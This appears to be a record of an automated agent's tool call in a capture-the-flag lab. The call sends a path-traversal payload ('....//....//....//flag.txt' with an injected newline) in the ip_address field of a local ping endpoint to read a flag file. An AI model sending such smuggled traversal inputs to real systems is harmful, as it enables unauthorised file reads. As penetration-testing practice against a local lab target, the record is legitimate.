# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with flag content if path traversal bypasses IP validation and reads /flag.txt","directly_call_identifier":"test_path_traversal_in_ip","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"ip_address=....//....//....//flag.txt\n2 packets transmitted, 2 received, 0% packet loss","content-type":"application/x-www-form-urlencoded","method":"POST","regexp-match":"flag\\{|CTF|error|Traceback|File","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32805/ping"},"next_movements":[{"id":"trigger_debug_traceback","op":"done"},{"content":"测试路径遍历payload作为ip_address值，验证解析器是否将其当作文件路径读取","id":"test_path_traversal_parser","op":"add"}]}
```

